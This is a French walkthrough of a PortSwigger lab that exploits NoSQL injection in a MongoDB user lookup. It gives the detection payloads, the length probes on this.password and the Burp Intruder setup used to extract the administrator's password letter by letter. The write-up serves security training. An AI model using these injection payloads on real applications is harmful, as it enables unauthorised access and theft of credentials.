---
icon: database
---

# Extraction de données via une injection NoSQL

### Exploiting NoSQL injection to extract data

{% embed url="https://portswigger.net/web-security/nosql-injection/lab-nosql-injection-extract-data" %}

**Contexte du laboratoire**

La fonctionnalité de recherche d’utilisateurs de ce laboratoire repose sur une base de données NoSQL **MongoDB**.\
Elle est vulnérable à une **injection NoSQL**.

**Objectif :**\
Extraire le mot de passe de l’utilisateur **administrator**, puis se connecter à son compte.

Un compte valide est fourni :

* **Identifiant :** `wiener`
* **Mot de passe :** `peter`

```bash
csrf=9FxorVglwXv5ZCx4bSUi29Bge07i8pJP&username=wiener&password=peter
```

<figure><img src="../../.gitbook/assets/{BFE9184B-88F3-460E-9E42-78A187F7CAF2}.png" alt=""><figcaption></figcaption></figure>

**Analyse du fonctionnement**

Après connexion avec `wiener:peter`, on observe que la requête suivante est envoyée en arrière-plan :

```bash
GET /user/lookup?user=
```

Cette requête permet d’énumérer des informations sur les utilisateurs.

* Exemple :

```bash
GET /user/lookup?user=administrator
```

<figure><img src="../../.gitbook/assets/{0DC947EF-F057-41E8-BCDB-1B9B1290954B}.png" alt=""><figcaption></figcaption></figure>

Le frontend affiche alors :

```bash
Your username is: wiener (role: user)
```

<figure><img src="../../.gitbook/assets/{81BAFA7D-4AB2-4B1C-9688-EB45B0598C3D}.png" alt=""><figcaption></figcaption></figure>

**Détection de la vulnérabilité NoSQL**

En injectant une simple apostrophe :

```bash
administrator'
```

Le serveur retourne une erreur :

```terraform
{
  "message": "There was an error getting user details"
}
```

<figure><img src="../../.gitbook/assets/{84D85DEC-5577-4A66-B50F-6ACA05636613}.png" alt=""><figcaption></figcaption></figure>

En revanche, en ajoutant une condition toujours vraie :

```bash
administrator' || true ||'
```

La requête est acceptée, ce qui confirme la présence d’une **injection NoSQL**.

**Extraction de la longueur du mot de passe**

On utilise l’attribut `this.password.length` pour déterminer la taille du mot de passe.

Exemple de test :

```bash
wiener' && this.password.length <40 ||'
wiener' && this.password.length == 5 ||'
```

Pour que cela fonctionne correctement, il est nécessaire **d’encoder les caractères `&&` en URL** :

```bash
wiener' %26%26 this.password.length == 5 ||'
```

**Application à l’administrateur**

<figure><img src="../../.gitbook/assets/{173DC55C-8E48-41CB-937A-B2E25D67F63D}.png" alt=""><figcaption></figcaption></figure>

En répétant la méthode avec l’utilisateur `administrator` :

```bash
administrator' && this.password.length == 8 ||'
administrator' %26%26 this.password.length == 8 ||'
```

La condition est validée, ce qui indique que le mot de passe de l’administrateur contient **8 caractères**.

<figure><img src="../../.gitbook/assets/{A3D23C39-D0D2-44F3-A65E-F138177D7C5C}.png" alt=""><figcaption></figcaption></figure>

**Extraction caractère par caractère**

On filtre ensuite par position :

```bash
administrator' %26%26 this.password[0]=='X
```

Cette requête est envoyée à **Intruder**.

<figure><img src="../../.gitbook/assets/{EF6F503B-6BCF-40F4-8E60-1FC47E633349}.png" alt=""><figcaption></figcaption></figure>

### **Attaque avec Intruder**

<figure><img src="../../.gitbook/assets/{E67B048A-B9E4-4000-A200-A4071FA859B2}.png" alt=""><figcaption></figcaption></figure>

Type d’attaque : **Cluster Bomb**

<figure><img src="../../.gitbook/assets/{C116629F-4883-4FD2-8680-7420ECF9D89C}.png" alt=""><figcaption></figcaption></figure>

Paramètres :

* Position du caractère : valeurs de `0` à `7`

<figure><img src="../../.gitbook/assets/{9229457B-E06D-4AF8-B3CB-D69AAAC36BA6}.png" alt=""><figcaption></figcaption></figure>

* Caractères testés : alphabet (dictionnaire de lettres)

<figure><img src="../../.gitbook/assets/{88D2F94D-60E6-4A0E-8C2F-3F0C8057631C}.png" alt=""><figcaption></figcaption></figure>

En analysant les réponses valides, on reconstitue le mot de passe.

| number | lette |
| ------ | ----- |
| 0      | v     |
| 1      | x     |
| 2      | t     |
| 3      | r     |
| 4      | m     |
| 5      | e     |
| 6      | z     |
| 7      | s     |

<figure><img src="../../.gitbook/assets/{A2E7C85B-2FB6-4C42-9CEB-37D71CCE24B3}.png" alt=""><figcaption></figcaption></figure>

**Résultat final**

**Mot de passe de l’utilisateur administrator :**

`vxtrmezs`

<figure><img src="../../.gitbook/assets/{A3688063-A0E5-48B6-A722-4F0007B5DE1D}.png" alt=""><figcaption></figcaption></figure>
